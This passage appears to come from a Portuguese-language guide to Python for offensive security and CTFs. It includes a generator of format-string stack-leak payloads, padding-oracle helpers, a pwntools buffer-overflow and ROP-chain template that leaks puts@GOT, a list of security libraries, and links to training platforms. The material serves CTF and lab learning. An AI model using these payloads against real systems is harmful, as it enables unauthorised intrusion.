def index_of_coincidence(text: str) -> float:
    text = [c.lower() for c in text if c.isalpha()]
    n = len(text)
    if n < 2: return 0
    freq = Counter(text)
    return sum(f * (f-1) for f in freq.values()) / (n * (n-1))
```

### Format string parser (CTF pwn)

```python
def craft_format_leak(offset: int, count: int = 10) -> list[str]:
    """Gera payloads de format string para leak de stack."""
    payloads = []
    for i in range(offset, offset + count):
        payloads.append(f"%{i}$p")  # Leak ponteiro
        payloads.append(f"%{i}$s")  # Leak string
        payloads.append(f"%{i}$x")  # Leak hex
    return payloads
```

### Padding Oracle helper

```python
def bytes_xor(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))

def pkcs7_unpad(data: bytes) -> bytes:
    pad_len = data[-1]
    if pad_len == 0 or pad_len > 16:
        raise ValueError("Padding inválido")
    if data[-pad_len:] != bytes([pad_len] * pad_len):
        raise ValueError("Padding inválido")
    return data[:-pad_len]

def pkcs7_pad(data: bytes, block_size: int = 16) -> bytes:
    pad_len = block_size - (len(data) % block_size)
    return data + bytes([pad_len] * pad_len)
```

---

## 15. Bibliotecas Indispensáveis

```bash
# Instalar tudo de uma vez
pip install requests beautifulsoup4 scapy dnspython \
            pycryptodome paramiko impacket \
            pwntools colorama tqdm rich \
            selenium playwright \
            python-nmap shodan censys
```

| Biblioteca | Uso em Segurança |
|---|---|
| `requests` | HTTP, fuzzing, exploits web |
| `scapy` | Manipulação de pacotes, sniffing |
| `pwntools` | CTF, exploits binários, format string |
| `impacket` | SMB, Kerberos, NTLM, protocolos Windows |
| `paramiko` | SSH — brute force, tunneling |
| `pycryptodome` | AES, RSA, hashing, crypto attacks |
| `dnspython` | DNS enum, zone transfer |
| `beautifulsoup4` | Parsing HTML, recon web |
| `rich` | Output colorido e profissional |
| `tqdm` | Barra de progresso para brute force |
| `python-nmap` | Wrapper do Nmap |
| `shodan` | API Shodan para OSINT |
| `selenium/playwright` | Automação de browser |

### Snippet pwntools (CTF binário)

```python
from pwn import *

# Conexão
p = process('./binario')          # Local
p = remote('ctf.exemplo.com', 1337)  # Remoto

# Cyclic para encontrar offset de buffer overflow
pattern = cyclic(200)
p.sendline(pattern)
p.wait()
core = p.corefile
offset = cyclic_find(core.eip)  # 32-bit
# offset = cyclic_find(core.read(core.rsp, 8))  # 64-bit
info(f"Offset: {offset}")

# Construir payload ROP
elf    = ELF('./binario')
libc   = ELF('./libc.so.6')
rop    = ROP(elf)

payload = flat(
    b'A' * offset,
    rop.ret,           # Stack alignment (64-bit)
    rop.rdi,           # pop rdi; ret
    elf.got['puts'],   # Leak puts@GOT
    elf.plt['puts'],   # puts()
    elf.symbols['main']  # Volta ao main
)
p.sendline(payload)
```

---

## Recursos de Estudo

| Plataforma | Link | Nível |
|---|---|---|
| HackTheBox | https://www.hackthebox.com | Júnior → Avançado |
| TryHackMe | https://tryhackme.com | Iniciante → Médio |
| PortSwigger Academy | https://portswigger.net/web-security | Web Especializado |
| PicoCTF | https://picoctf.org | CTF Iniciante |
| pwn.college | https://pwn.college | Binário / Pwn |
| OWASP WebGoat | https://owasp.org/www-project-webgoat | Web Lab Local |
| VulnHub | https://www.vulnhub.com | VMs para lab local |

---

## Licença

MIT — Para uso exclusivo em ambientes autorizados: laboratórios, CTFs, bug bounty, e pentest com contrato.

> *"Know your enemy and know yourself; in a hundred battles, you will never be defeated."* — Sun Tzu
